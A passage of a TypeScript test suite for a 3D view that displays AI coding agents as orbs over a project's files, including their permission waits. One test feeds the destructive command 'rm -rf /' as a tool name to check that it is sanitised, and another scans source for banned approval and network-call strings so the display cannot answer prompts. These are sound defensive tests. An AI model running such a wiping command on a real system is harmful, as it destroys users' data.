    view.setReport(report([orb('a', 'working', path(700))]), places, 1400);
    runTo(view, 1400, 2400);
    expect(view.slot[0]).toBe(700);
    expect(view.rankCount).toBe(0);
    expect(apart(view.at, 0, places.xyz, 2100)).toBe(0);
  });

  it('keeps an orb\'s motion from one report to the next, whatever order they come in, and forgets one the report drops', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    view.setReport(report([orb('a', 'working', path(100)), orb('b', 'idle', path(200))]), places, 0);
    view.advance(400);
    view.setReport(report([orb('a', 'working', path(3000)), orb('b', 'idle', path(200))]), places, 400);
    runTo(view, 400, 900);
    const mid = Float64Array.from(view.at.subarray(0, 3));
    // The same two, the other way round, and a third.
    view.setReport(report([orb('c', 'working', path(50)), orb('b', 'idle', path(200)), orb('a', 'working', path(3000))]), places, 900);
    expect(view.indexOf('a')).toBe(2);
    expect(Array.from(view.at.subarray(6, 9))).toEqual(Array.from(mid));
    expect(view.moving[2]).toBe(1);
    expect(view.moving[1]).toBe(0);
    expect(view.shown[1]).toBe(1);
    expect(view.shown[0]).toBe(0);
    view.setReport(report([orb('b', 'idle', path(200))]), places, 950);
    expect(view.count).toBe(1);
    expect(view.indexOf('a')).toBe(-1);
    view.setReport(null, places, 1000);
    expect(view.count).toBe(0);
  });

  it('three at one place are told so and take their places in a fan; one that leaves closes it up', () => {
    const { view, places, path } = setup([orb('a', 'working', 'x')]);
    view.setReport(report([orb('a', 'working', path(100)), orb('b', 'idle', path(100)), orb('c', 'working', path(100)), orb('d', 'idle', path(900))]), places, 0);
    expect(Array.from(view.fanCount.subarray(0, 4))).toEqual([3, 3, 3, 1]);
    expect(Array.from(view.fanIndex.subarray(0, 4))).toEqual([0, 1, 2, 0]);
    view.advance(100);
    view.advance(200);
    view.advance(1500);
    expect([view.fanAt[0], view.fanAt[2], view.fanAt[4]]).toEqual([-ORB.fanPitch, 0, ORB.fanPitch]);
    view.setReport(report([orb('a', 'working', path(100)), orb('c', 'working', path(100)), orb('d', 'idle', path(900))]), places, 1500);
    // The two that are left slide together: sprung, not cut.
    view.advance(1500 + 4 * WB_STEP_MS);
    expect(view.fanAt[0]).toBeGreaterThan(-ORB.fanPitch);
    expect(view.fanAt[0]).toBeLessThan(-ORB.fanPitch / 2);
    runTo(view, 1500 + 4 * WB_STEP_MS, 2700);
    expect([view.fanAt[0], view.fanAt[2]]).toEqual([-ORB.fanPitch / 2, ORB.fanPitch / 2]);
  });

  it('a step of every orb allocates nothing: sixty thousand frames with thirty-two on the move leave the heap where it was', () => {
    const { places, path } = testMap();
    const view = new AgentsView();
    const make = (k: number): AgentOrb[] => Array.from({ length: AGENTS_MAX }, (_, i) => orb(`s${i}`, i % 3 ? 'working' : 'idle', path((i * 131 + k * 977) % 4096)));
    const reports = [report(make(0)), report(make(1)), report(make(2))];
    view.setReport(reports[0]!, places, 0);
    // The clock is the view's own register: a number kept in a closure would itself be boxed every frame, and this measure would see it.
    const clock = view.clock;
    clock[0] = 0;
    const frame = (): void => { clock[0] = clock[0]! + FRAME; view.run(); };
    const moved = heapMoved(60_000, frame);
    // One 16-byte number a frame would be a megabyte a batch.
    expect(moved).toBeLessThan(64 * 1024);
    // And ON THE MOVE: a report is an event and may allocate; the frames after it, with all thirty-two travelling, may not.
    for (let k = 0; k < 30; k++) { view.setReport(reports[k % 3]!, places, clock[0]!); for (let i = 0; i < 150; i++) frame(); }
    const deltas: number[] = [];
    for (let k = 0; k < 41; k++) {
      view.setReport(reports[k % 3]!, places, clock[0]!);
      frame();
      expect(view.atRest).toBe(false);
      const before = getHeapStatistics().used_heap_size;
      for (let i = 0; i < 150; i++) frame();
      deltas.push(getHeapStatistics().used_heap_size - before);
    }
    // 150 frames of travel: one boxed number a frame would be 2,400 bytes.
    expect(deltas.sort((a, b) => a - b)[20]!).toBeLessThan(1200);
  });
});

describe('what happened, for whoever wires the sound and the wrist', () => {
  const kinds = (view: AgentsView): string[] => view.events.slice(0, view.eventCount).map((e) => `${e.kind}:${e.id}`);

  it('says a wait began once, that it ended, and everything else that changed between two reports', () => {
    const { places, path } = testMap();
    const view = new AgentsView();
    view.setReport(report([orb('a', 'working', path(1)), orb('b', 'waiting', path(2), { wait: { since: NOW, kind: 'question' } })]), places, 0);
    expect(kinds(view).sort()).toEqual(['arrived:a', 'arrived:b', 'wait-began:b']);
    view.clearEvents();
    // The same report again: nothing happened.
    view.setReport(report([orb('a', 'working', path(1)), orb('b', 'waiting', path(2), { wait: { since: NOW, kind: 'question' } })]), places, 100);
    expect(kinds(view)).toEqual([]);
    // b is answered and works on; a begins to wait, somewhere else; c arrives.
    view.setReport(report([orb('a', 'waiting', path(5), { wait: { since: NOW, kind: 'permission', tool: 'Bash' } }), orb('b', 'working', path(2)), orb('c', 'idle', path(3))]), places, 200);
    expect(kinds(view).sort()).toEqual(['arrived:c', 'moved:a', 'wait-began:a', 'wait-ended:b']);
    view.clearEvents();
    // b's turn ends; a's session goes away while it was waiting; c ends.
    view.setReport(report([orb('b', 'idle', path(2)), orb('c', 'ended', path(3))]), places, 300);
    expect(kinds(view).sort()).toEqual(['ended:c', 'left:a', 'turn-ended:b', 'wait-ended:a']);
    expect(view.waiting).toBe(0);
  });

  it('knows who is waiting, in the report\'s order, and steps through them round and round', () => {
    const { places, path } = testMap();
    const view = new AgentsView();
    const w = { wait: { since: NOW, kind: 'input' as const } };
    view.setReport(report([orb('a', 'waiting', path(1), w), orb('b', 'working', path(2)), orb('c', 'waiting', path(3), w), orb('d', 'waiting', undefined, w)]), places, 0);
    expect(view.waiting).toBe(3);
    expect(Array.from(view.waitOrder.subarray(0, 3))).toEqual([0, 2, 3]);
    expect([view.nextWaiting(-1), view.nextWaiting(0), view.nextWaiting(2), view.nextWaiting(3)]).toEqual([0, 2, 3, 0]);
    view.setReport(report([orb('b', 'working', path(2))]), places, 10);
    expect(view.nextWaiting(-1)).toBe(-1);
  });

  it('a new wait deserves a sound and the wrist; an orb moving deserves neither; and nothing is declared that the sound cannot play', () => {
    expect(AGENT_CUES['wait-began'].sound).toBe('waiting-on');
    expect(AGENT_CUES['wait-began'].wrist).toBe('long');
    // The message's own rhythm: long, short, short (docs/14-WORKBENCH-IDEAS § 4, M1), once more after a minute and then never.
    expect(AGENT_CUES['wait-began'].rhythm).toEqual([180, 120, 40, 80, 40]);
    expect(AGENT_CUES['wait-began'].againAfterMs).toBe(60_000);
    for (const quiet of ['moved', 'arrived', 'left', 'turn-ended', 'ended'] as AgentEventKind[]) expect(AGENT_CUES[quiet], quiet).toMatchObject({ sound: null, wrist: null });
    for (const [kind, cue] of Object.entries(AGENT_CUES)) {
      expect(['waiting-on', 'waiting-off', 'tap', 'refuse', null], kind).toContain(cue.sound);
      expect(['tick', 'double', 'long', null], kind).toContain(cue.wrist);
      expect(cue.why.length, kind).toBeGreaterThan(20);
    }
    expect(agentSound('wait-began', 's1', 500)).toEqual({ kind: 'waiting', t: 500, id: 's1', on: true });
    expect(agentSound('wait-ended', 's1', 900)).toEqual({ kind: 'waiting', t: 900, id: 's1', on: false });
    // Known only from a transcript, a "wait" may be a long command: its mark is drawn and nothing sounds.
    expect(agentSound('wait-began', 's1', 500, true)).toBeNull();
    expect(agentSound('moved', 's1', 1)).toBeNull();
    expect(agentSound('go-to-terminal', 's1', 1)).toMatchObject({ kind: 'tap' });
    expect(agentSound('no-terminal', 's1', 1)).toEqual({ kind: 'refuse', t: 1 });
  });
});

describe('the waiting mark: what it says', () => {
  it('says the kind, and the tool\'s NAME when a permission has one', () => {
    expect(waitLine('permission', 'Bash')).toBe('PERMISSION: BASH');
    expect(waitLine('permission')).toBe('PERMISSION');
    expect(waitLine('permission', 'Bash(rm -rf /)')).toBe('PERMISSION: BASH');
    expect(waitLine('question', 'Bash')).toBe('A QUESTION');
    expect(waitLine('input')).toBe('YOUR TURN');
    expect(waitLine('unknown')).toBe('WAITING');
    expect(WAIT_KINDS).toEqual(['permission', 'question', 'input', 'unknown']);
  });

  it('says how long: seconds, then minutes, then hours and minutes, then days and hours; the fields and the words agree', () => {
    const cases: [number, string][] = [[0, '0 S'], [999, '0 S'], [45_000, '45 S'], [59_999, '59 S'], [60_000, '1 MIN'], [125_000, '2 MIN'], [3_599_000, '59 MIN'], [3_600_000, '1 H 0 MIN'], [4_320_000, '1 H 12 MIN'], [86_400_000, '1 D 0 H'], [3 * 86_400_000 + 4 * 3_600_000, '3 D 4 H'], [-5, '0 S'], [Number.NaN, '0 S']];
    const f = new Int32Array(4);
    for (const [ms, words] of cases) {
      expect(waitedWords(ms), `${ms}`).toBe(words);
      waitedFields(ms, f);
      const units = ['S', 'MIN', 'H', 'D'];
      expect(f[2]! < 0 ? `${f[0]} ${units[f[1]!]}` : `${f[0]} ${units[f[1]!]} ${f[2]} ${units[f[3]!]}`).toBe(words);
    }
  });

  it('is CALM: it blinks once a second and no faster, and under reduced motion not at all', () => {
    let flips = 0, was = waitBlink(0, false);
    for (let ms = 1; ms <= 10_000; ms++) { const on = waitBlink(ms, false); if (on !== was) flips++; was = on; }
    // Ten seconds: ten flashes, which is twenty changes of state.
    expect(flips).toBe(20);
    expect(WAIT_BLINK_MS).toBeGreaterThanOrEqual(1000);
    expect(waitBlink(0, false)).toBe(true);
    for (let ms = 0; ms < 3000; ms += 37) expect(waitBlink(ms, true)).toBe(true);
    // The brackets close in two steps of the twelve-a-second timeline, and then stand still.
    expect([bracketGap(0, false), bracketGap(80, false), bracketGap(90, false), bracketGap(160, false), bracketGap(170, false), bracketGap(60_000, false)]).toEqual([4, 4, 2, 2, 0, 0]);
    expect(bracketGap(0, true)).toBe(0);
  });

  it('names an agent as it was named, or as UNNAMED with the start of its real session id: never a name of its own making', () => {
    expect(orbTitle({ id: 'abcdef123456', label: 'Builder' })).toBe('BUILDER');
    expect(orbTitle({ id: 'abcdef123456' })).toBe('UNNAMED ABCDEF');
    expect(orbTitle({ id: 'abcdef123456', label: 'a very long name for an agent indeed' }).length).toBeLessThanOrEqual(18);
    expect(clipWords('héllo  wörld', 20)).toBe('H?LLO W?RLD');
  });

  it('says in words everything the picture says by shape', () => {
    const waiting = orb('abcdef12', 'waiting', 'c:/test/repo/src/main.ts', { label: 'Builder', wait: { since: NOW - 125_000, kind: 'permission', tool: 'Bash' }, console: true });
    expect(orbWords(waiting, NOW, true)).toEqual({ title: 'BUILDER', state: 'WAITING', place: 'AT MAIN.TS', wait: 'PERMISSION: BASH — 2 MIN', leads: 'GO TO TERMINAL' });
    const late = orbWords({ ...waiting, source: 'transcript', console: false }, NOW, true);
    expect(late.state).toMatch(/READ FROM ITS TRANSCRIPT, SECONDS LATE/);
    expect(late.wait).toBe('PERMISSION: BASH — ABOUT 2 MIN');
    expect(late.leads).toMatch(/NO TAB IN THE CONSOLE/);
    expect(orbWords(orb('s', 'idle', undefined), NOW, false).place).toMatch(/NO PLACE KNOWN/);
    expect(orbWords(orb('s', 'idle', 'c:/x/y.ts'), NOW, false).place).toMatch(/NOT ON THE MAP/);
    expect(orbWords(orb('s', 'idle', 'c:/x/y.ts'), NOW, true)).toMatchObject({ wait: null, leads: null });
  });
});

describe('the waiting mark: where it is for the eye', () => {
  const ask = (x: number, y: number, z: number, aspect = 16 / 9): { inView: boolean; x: number; y: number; dir: number; turn: number } => {
    const fy = 1 / Math.tan(42 * DEG), fx = fy / aspect;
    EDGE[0] = x; EDGE[1] = y; EDGE[2] = z; EDGE[3] = fx; EDGE[4] = aspect >= 1 ? fy : fy * aspect; EDGE[5] = aspect; EDGE[6] = 0.1; EDGE[7] = 0.1;
    const inView = edgeMarkR() === 1;
    return { inView, x: EDGE[8]!, y: EDGE[9]!, dir: EDGE[10]!, turn: EDGE[11]! };
  };

  it('straight ahead is in view, at the middle', () => {
    const r = ask(0, 0, -1);
    expect(r.inView).toBe(true);
    expect([r.x, r.y]).toEqual([0, 0]);
    expect(r.turn).toBe(0);
  });

  it('behind him: not in view, and its mark is at the edge on the side the shortest turn is', () => {
    // Behind and a little to the right: turn right. Behind and to the left: turn left. Above and behind: up.
    expect(ask(0.3, 0, 1)).toMatchObject({ inView: false, dir: 0 });
    expect(ask(0.3, 0, 1).x).toBeCloseTo(0.9, 9);
    expect(ask(-0.3, 0, 1)).toMatchObject({ inView: false, dir: 4 });
    expect(ask(-0.3, 0, 1).x).toBeCloseTo(-0.9, 9);
    expect(ask(0, 0.5, 1)).toMatchObject({ inView: false, dir: 2 });
    expect(ask(0, 0.5, 1).y).toBeCloseTo(0.9, 9);
    expect(ask(0, -0.5, 0.2)).toMatchObject({ inView: false, dir: 6 });
    expect(ask(0.3, 0, 1).turn).toBeGreaterThan(Math.PI / 2);
  });

  it('exactly behind him there is no shortest way: the mark goes to the right, always the same', () => {
    const r = ask(0, 0, 1);
    expect(r).toMatchObject({ inView: false, dir: 0 });
    expect(r.x).toBeCloseTo(0.9, 9);
    expect(r.y).toBe(0);
    expect(r.turn).toBeCloseTo(Math.PI, 9);
  });

  it('in front but off the canvas is not in view either, and the mark is toward it', () => {
    const r = ask(3, 0.2, -1);
    expect(r.inView).toBe(false);
    expect(r.dir).toBe(0);
    expect(r.x).toBeCloseTo(0.9, 9);
    // Just inside the canvas but not clear of its edge counts as out: the whole orb has to be on the picture.
    const fy = 1 / Math.tan(42 * DEG);
    expect(ask((0.95 * (16 / 9)) / fy, 0, -1).inView).toBe(false);
    expect(ask((0.85 * (16 / 9)) / fy, 0, -1).inView).toBe(true);
  });

  it('for a thousand directions: the mark is on the inset edge, and on the side of the turn', () => {
    let seed = 12345;
    const rnd = (): number => { seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0; return seed / 0x100000000 - 0.5; };
    for (const aspect of [16 / 9, 9 / 16]) {
      let out = 0;
      for (let i = 0; i < 1000; i++) {
        const x = rnd() * 4, y = rnd() * 4, z = rnd() * 2;
        const r = ask(x, y, z, aspect);
        if (r.inView) { expect(Math.abs(r.x) <= 0.9 && Math.abs(r.y) <= 0.9).toBe(true); continue; }
        out++;
        expect(Math.max(Math.abs(r.x), Math.abs(r.y))).toBeCloseTo(0.9, 9);
        expect(Math.abs(r.x)).toBeLessThanOrEqual(0.9 + 1e-9);
        expect(Math.abs(r.y)).toBeLessThanOrEqual(0.9 + 1e-9);
        // On the screen, in pixels, the mark lies the way of (x, y): the axis of the shortest turn is across it.
        const px = r.x * aspect, py = r.y;
        expect(px * x + py * y).toBeGreaterThan(0);
        expect(Math.abs(px * y - py * x)).toBeLessThan(1e-6 * (Math.hypot(px, py) * Math.hypot(x, y)) + 1e-9);
        // And the arrow is the nearest of the eight to that way.
        const a = Math.atan2(y, x), want = (r.dir * Math.PI) / 4;
        expect(Math.abs(Math.atan2(Math.sin(a - want), Math.cos(a - want)))).toBeLessThanOrEqual(Math.PI / 8 + 1e-9);
      }
      expect(out).toBeGreaterThan(300);
    }
  });
});

describe('THE RULE THAT DOES NOT MOVE: the waiting mark shows a wait and never answers it', () => {
  const waiting = (console: boolean): AgentOrb => orb('sess-1', 'waiting', undefined, { wait: { since: NOW, kind: 'permission', tool: 'Bash' }, console });

  it('leads to one thing only: that agent\'s terminal, when it has a tab; else nothing', () => {
    expect(waitDeed(waiting(true))).toEqual({ deed: 'go-to-terminal', session: 'sess-1' });
    expect(waitDeed(waiting(false))).toBeNull();
    expect(waitDeed(orb('sess-1', 'working', undefined, { console: true }))).toBeNull();
    expect(orbDeeds(waiting(true))).toEqual([{ deed: 'go-to-terminal', session: 'sess-1' }]);
    expect(orbDeeds(waiting(false))).toEqual([]);
  });

  it('offers no deed that speaks to an agent, in any state; and every deed it names is on the closed list and is not destruction', () => {
    for (const state of AGENT_STATES) {
      for (const console of [true, false]) {
        const deeds = orbDeeds(orb('s', state, undefined, { console, ...(state === 'waiting' ? { wait: { since: NOW, kind: 'input' as const } } : {}) }));
        for (const d of deeds) {
          expect(Object.keys(DEED_RULES), `${state}`).toContain(d.deed);
          expect(DEED_RULES[d.deed].class, `${state} ${d.deed}`).not.toBe('speak');
          expect(d.deed).not.toBe('brief');
          // Anything it leads to, a hand may ask for: none of it hands words to an agent.
          expect(deedAllowed(d.deed, 'hand')).toBe(true);
        }
        if (state === 'waiting') expect(deeds.every((d) => d.deed === 'go-to-terminal')).toBe(true);
        if (state === 'ended') expect(deeds.some((d) => d.deed === 'go-to-terminal')).toBe(false);
      }
    }
  });

  it('the layer is no control: it has no way to approve, deny, answer or type, and neither half names one', () => {
    const { gl } = fakeGl(false);
    const layer = new AgentsLayer(gl);
    const methods = [...Object.getOwnPropertyNames(Object.getPrototypeOf(layer)), ...Object.getOwnPropertyNames(layer)].filter((n) => typeof (layer as unknown as Record<string, unknown>)[n] === 'function' && n !== 'constructor' && n !== 'clock');
    // Everything it can be asked: data in, questions about what is where, the frame.
    expect(methods.sort()).toEqual(['brackets', 'destroy', 'draw', 'locate', 'marks', 'orb', 'pick', 'plate', 'rankWords', 'setReducedMotion', 'setReport', 'setSnapshot', 'stats', 'trail', 'waited', 'waitingAfter', 'where'].sort());
    for (const file of ['src/renderer/hologram/agents-layer.ts', 'packages/shared/workbench-agents-view.ts']) {
      const code = readFileSync(file, 'utf8').replace(/\/\*[\s\S]*?\*\/|\/\/.*$/gm, '');
      for (const banned of ['approve', 'deny', 'allow(', 'grant', 'reject', 'respond', 'sendKeys', 'ipcRenderer', 'window.skynet', 'addEventListener', 'onclick', 'keydown', "deed: 'brief'"]) expect(code.toLowerCase(), `${file}: ${banned}`).not.toContain(banned.toLowerCase());
      // It reaches nothing outside the window. (`texelFetch` is the shader reading its own atlas.)
      expect(code).not.toMatch(/\bfetch\(|XMLHttpRequest|WebSocket/);
    }
  });
});

/* ────────────────────────── the layer, against a GL that draws nothing ────────────────────────── */

/** Sprites that are a given bitmap of the atlas. */
const ofBitmap = (sprites: readonly Sprite[], u: number, v: number): Sprite[] => sprites.filter((s) => s.u === u && s.v === v);
const ringU = (variant: number): number => AGENT_ATLAS.ringX + variant * AGENT_ATLAS.ringPitch;
const clockOf = (ms: number): { time: number } => ({ time: ms });

/** A layer with a report on a map, drawn until it is fully there. Returns what the last frame wrote. */
function drawn(orbs: AgentOrb[], opts: { width?: number; height?: number; ms?: number } = {}): { layer: AgentsLayer; fake: ReturnType<typeof fakeGl>; places: PlaceIndex; frame: ReturnType<typeof insideFrame>; t: number } {
  const fake = fakeGl();
  const layer = new AgentsLayer(fake.gl);
  const { snapshot } = testMap();
  layer.clock = () => NOW;
  layer.setSnapshot(snapshot);
  layer.setReport(report(orbs), clockOf(0));
  const frame = insideFrame(opts.width ?? 960, opts.height ?? 540);
  let t = 0;
  const until = opts.ms ?? 1200;
  for (; t <= until; t += FRAME) { fake.reset(); layer.draw(frame, DRIVE, clockOf(t)); }
  return { layer, fake, places: layer.places, frame, t: t - FRAME };
}

describe('the layer: what it writes', () => {
  const places = testMap().places;
  const ahead = slotToward(places, 0, 0, -1);
  const behindSlot = slotToward(places, 0, 0, 1);
  const p = (slot: number): string => `c:/test/repo/file-${slot}.ts`;

  it('outside the globe it draws nothing and touches no GL state', () => {
    const fake = fakeGl();
    const layer = new AgentsLayer(fake.gl);
    layer.setSnapshot(testMap().snapshot);
    layer.setReport(report([orb('a', 'working', p(ahead))]), clockOf(0));
    fake.reset();
    for (const enter of [0, 0.3, 0.6]) layer.draw(insideFrame(960, 540, enter), DRIVE, clockOf(100));
    expect(fake.calls.size).toBe(0);
    expect(wallAlpha(insideFrame(960, 540, 0).pose)).toBe(0);
    expect(wallAlpha(insideFrame(960, 540, 1).pose)).toBe(1);
    // In sixteenths on the way: an ordered dissolve, never a fade.
    for (const enter of [0.75, 0.8, 0.85, 0.9]) { const a = wallAlpha(insideFrame(960, 540, enter).pose); expect(Number.isInteger(a * 16)).toBe(true); }
    layer.enabled = false;
    layer.draw(insideFrame(), DRIVE, clockOf(200));
    expect(fake.calls.size).toBe(0);
  });

  it('with no report it draws nothing', () => {
    const fake = fakeGl();
    const layer = new AgentsLayer(fake.gl);
    fake.reset();
    layer.draw(insideFrame(), DRIVE, clockOf(0));
    expect(fake.calls.get('drawArraysInstanced') ?? 0).toBe(0);
  });

  it('an orb is a ring round its hallmark, on glass, on a trunk, hung from the point of the sphere its file is at', () => {
    const { fake, places: pl } = drawn([orb('a', 'idle', p(ahead), { hallmark: 9 })]);
    const A = AGENT_ATLAS;
    const ring = ofBitmap(fake.sprites, ringU(RING.open), A.ringY);
    const mark = ofBitmap(fake.sprites, A.hallX + 9 * A.hallPitch, A.hallY);
    const glass = ofBitmap(fake.sprites, ringU(RING.disc), A.ringY);
    expect([ring.length, mark.length, glass.length]).toEqual([1, 1, 1]);
    for (const s of [ring[0]!, mark[0]!, glass[0]!]) {
      expect(s.kind).toBe(ANCHOR.wallScaled);
      expect([s.ax, s.ay, s.az].map((v) => +v.toFixed(5))).toEqual([pl.xyz[ahead * 3]!, pl.xyz[ahead * 3 + 1]!, pl.xyz[ahead * 3 + 2]!].map((v) => +v.toFixed(5)));
    }
    // Two picture pixels to the orb's pixel; the hallmark in the middle of the ring; the orb standing above its place.
    expect([ring[0]!.w, ring[0]!.h, ring[0]!.scale]).toEqual([26, 26, 2]);
    expect([mark[0]!.x - ring[0]!.x, mark[0]!.y - ring[0]!.y, mark[0]!.w]).toEqual([6, 6, 14]);
    expect(ring[0]!.y).toBe(ORB.rise);
    expect(ring[0]!.x + ring[0]!.w / 2).toBe(0);
    // The glass puts out the wall behind the hallmark; the ring and the hallmark only add light.
    expect(glass[0]!.knock).toBeGreaterThan(0.8);
    expect(ring[0]!.knock + mark[0]!.knock).toBe(0);
    // A trunk from the top of its place to the orb's foot.
    const trunk = fake.sprites.filter((s) => s.u < 0 && s.w === 2 && s.x === -1);
    expect(trunk).toHaveLength(1);
    expect([trunk[0]!.y, trunk[0]!.y + trunk[0]!.h]).toEqual([ORB.trunkFrom, ORB.rise]);
    // The blend is put back as the intensity pass has it.
    expect(fake.blends[fake.blends.length - 1]).toEqual([21, 21]);
  });

  it('every number it writes is a whole number of pixels, and every light is light (no colour, nothing negative)', () => {
    const w = { wait: { since: NOW - 95_000, kind: 'permission' as const, tool: 'Bash' }, console: true };
    const { fake } = drawn([orb('w', 'waiting', p(ahead), w), orb('x', 'waiting', p(behindSlot), w), orb('a', 'working', p(slotToward(places, 0.3, 0.2, -1))), orb('r', 'idle', undefined), orb('e', 'ended', p(slotToward(places, -0.3, 0, -1)), { source: 'transcript' }), orb('u', 'unknown', p(slotToward(places, 0, -0.3, -1)))]);
    expect(fake.sprites.length).toBeGreaterThan(100);
    for (const s of fake.sprites) {
      for (const v of [s.x, s.y, s.w, s.h, s.ox, s.oy, s.scale]) expect(Number.isInteger(v), JSON.stringify(s)).toBe(true);
      if (s.kind === ANCHOR.screen) expect(Number.isInteger(s.ax) && Number.isInteger(s.ay)).toBe(true);
      expect(s.w > 0 && s.h > 0 && s.scale >= 1).toBe(true);
      expect(s.light).toBeGreaterThanOrEqual(0);
      expect(s.light).toBeLessThanOrEqual(1.5);
      expect(s.knock >= 0 && s.knock <= 1 && s.cover > 0 && s.cover <= 1).toBe(true);
    }
  });

  it('three at one place fan out on one trunk and none lies on another, at any scale the tile is drawn at', () => {
    const { fake } = drawn([orb('a', 'working', p(ahead)), orb('b', 'idle', p(ahead)), orb('c', 'working', p(ahead), { source: 'transcript' })]);
    const rings = fake.sprites.filter((s) => s.v === AGENT_ATLAS.ringY && s.u < ringU(RING.disc) && s.kind === ANCHOR.wallScaled);
    expect(rings).toHaveLength(3);
    // One place: the same anchor for all three.
    expect(new Set(rings.map((s) => `${s.ax},${s.ay},${s.az}`)).size).toBe(1);
    const xs = rings.map((s) => s.x).sort((a, b) => a - b);
    // Their offsets are multiplied together by the tile's scale on the GPU: apart at one, they are apart at two and three.
    expect(xs[1]! - xs[0]!).toBeGreaterThanOrEqual(26);
    expect(xs[2]! - xs[1]!).toBeGreaterThanOrEqual(26);
    expect(xs[0]! + 13).toBe(-ORB.fanPitch);
    // One trunk and one bus for the place, and a stub to each.
    const bus = fake.sprites.filter((s) => s.u < 0 && s.h === 1 && s.y === ORB.bus);
    expect(bus).toHaveLength(1);
    expect([bus[0]!.x, bus[0]!.x + bus[0]!.w]).toEqual([-ORB.fanPitch - 1, ORB.fanPitch + 1]);
    expect(fake.sprites.filter((s) => s.u < 0 && s.w === 2 && s.y === ORB.bus + 1)).toHaveLength(3);
  });

  it('its state is in what is drawn: a packet on the ring only while a turn runs; an ended orb sunk onto its place; a transcript\'s ring dotted', () => {
    const packets = (sprites: readonly Sprite[]): Sprite[] => sprites.filter((s) => s.u < 0 && s.w === 2 && s.h === 2 && s.light > 0.8);
    const working = drawn([orb('a', 'working', p(ahead))]);
    expect(packets(working.fake.sprites)).toHaveLength(3);
    // It goes round: a pixel of the ring a step of the twelve-a-second timeline.
    const at = (ms: number): string => { working.fake.reset(); working.layer.draw(working.frame, DRIVE, clockOf(ms)); return packets(working.fake.sprites).map((s) => `${s.x},${s.y}`).join(' '); };
    expect(at(5000)).toBe(at(5000 + 40));
    expect(at(5000)).not.toBe(at(5000 + 100));
    working.layer.setReducedMotion(true);
    expect(at(6000)).toBe(at(7000));
    for (const state of ['idle', 'waiting', 'ended', 'unknown'] as const) {
      const d = drawn([orb('a', state, p(ahead), state === 'waiting' ? { wait: { since: NOW, kind: 'input' } } : {})]);
      expect(packets(d.fake.sprites).length, state).toBe(0);
    }
    const ended = drawn([orb('a', 'ended', p(ahead))]);
    const ring = ofBitmap(ended.fake.sprites, ringU(RING.closed), AGENT_ATLAS.ringY);
    expect(ring).toHaveLength(1);
    expect(ring[0]!.y).toBe(ORB.sunk);
    expect(ended.fake.sprites.filter((s) => s.u < 0)).toHaveLength(0);
    const late = drawn([orb('a', 'idle', p(ahead), { source: 'transcript' })]);
    expect(ofBitmap(late.fake.sprites, ringU(RING.openDotted), AGENT_ATLAS.ringY)).toHaveLength(1);
    expect(ofBitmap(late.fake.sprites, ringU(RING.open), AGENT_ATLAS.ringY)).toHaveLength(0);
    const unknown = drawn([orb('a', 'unknown', p(ahead), { hallmark: 4 })]);
    expect(ofBitmap(unknown.fake.sprites, AGENT_ATLAS.hallX + 4 * AGENT_ATLAS.hallPitch, AGENT_ATLAS.hallY)[0]!.dotted).toBe(1);
  });

  it('a travelling orb draws its trail as dashes from fixed points of the way, an exact number of pixels long, two lit rows between two dark', () => {
    const from = slotToward(places, -0.5, 0, -1), to = slotToward(places, 0.5, 0.1, -1);
    const d = drawn([orb('a', 'working', p(from))]);
    d.layer.setReport(report([orb('a', 'working', p(to))]), clockOf(d.t));
    let t = d.t;
    const firsts: string[] = [];
    for (let i = 0; i < 30; i++) { t += FRAME; d.fake.reset(); d.layer.draw(d.frame, DRIVE, clockOf(t)); if (d.fake.dashes.length) firsts.push(d.fake.dashes[0]!.slice(0, 3).map((v) => v.toFixed(6)).join(',')); }
    expect(d.fake.dashes.length).toBeGreaterThanOrEqual(2 * DASH_ROWS);
    expect(d.fake.dashes.length % DASH_ROWS).toBe(0);
    // Every dash begins where the one before it was measured from: the same point of the way, frame after frame.
    expect(new Set(firsts).size).toBe(1);
    for (let i = 0; i < d.fake.dashes.length; i += DASH_ROWS) {
      const rows = d.fake.dashes.slice(i, i + DASH_ROWS);
      const a = rows[0]!;
      // Four rows of one dash: the same two points of the way and the same length, a whole number of pixels.
      for (const r of rows) { expect(r.slice(0, 3)).toEqual(a.slice(0, 3)); expect(r.slice(4, 8)).toEqual(a.slice(4, 8)); }
      expect(a[7]).toBe(AGENT_MOTION.dashPx);
      // Two dark rows first (rows 2 and 3: no light), then two lit (rows 0 and 1), so the light lies over the dark.
      expect(rows.map((r) => Math.floor(r[3]! / 2))).toEqual([2, 3, 0, 1]);
      expect(rows[0]![3]! - 4).toBe(0);
      expect(rows[1]![3]! - 6).toBe(0);
      const light = rows[2]![3]!;
      expect(rows[3]![3]! - 2).toBeCloseTo(light, 6);
      // Never nothing, and never brighter than the packet on the orb it follows.
      expect(light).toBeGreaterThan(0.3);
      expect(light).toBeLessThanOrEqual(1.31);
      // From one fixed point of the way to the next: the same arc every time, on the wall.
      expect(Math.hypot(a[0]!, a[1]!, a[2]!)).toBeCloseTo(1, 5);
      expect(angle(a, 0, a, 4)).toBeCloseTo(AGENT_MOTION.dashRad, 4);
    }
    // Fainter where it set off than where it is: which way it went.
    expect(d.fake.dashes[2]![3]!).toBeLessThan(d.fake.dashes[d.fake.dashes.length - 2]![3]!);
    expect(d.fake.dashes[2]![3]!).toBeLessThan(1);
    // And the first of them starts where the orb set off.
    expect(apart(d.fake.dashes[0]!, 0, d.places.xyz, from * 3)).toBeLessThan(1e-6);
    // Arrived, the trail is drawn in and gone.
    for (let i = 0; i < 600; i++) { t += FRAME; d.fake.reset(); d.layer.draw(d.frame, DRIVE, clockOf(t)); }
    expect(d.fake.dashes).toHaveLength(0);
  });

  it('agents with no known place are drawn in the rank: hung from the picture, never from the wall, under NO KNOWN PLACE', () => {
    const { fake, layer } = drawn([orb('a', 'working', undefined), orb('b', 'idle', 'c:/not/on/the/map.ts'), orb('c', 'idle', p(ahead))]);
    const rings = fake.sprites.filter((s) => s.v === AGENT_ATLAS.ringY && s.u < ringU(RING.disc));
    expect(rings.filter((s) => s.kind === ANCHOR.screen)).toHaveLength(2);
    expect(rings.filter((s) => s.kind === ANCHOR.wallScaled)).toHaveLength(1);
    expect(wordsOf(fake.sprites)).toContain('NO KNOWN PLACE');
    expect(layer.stats().ranked).toBe(2);
    // At the foot of the view.
    for (const s of rings.filter((r) => r.kind === ANCHOR.screen)) expect(s.ay).toBeLessThan(60);
    const none = drawn([orb('c', 'idle', p(ahead))]);
    expect(wordsOf(none.fake.sprites)).not.toContain('NO KNOWN PLACE');
  });
});

describe('the layer: THE WAITING MARK', () => {
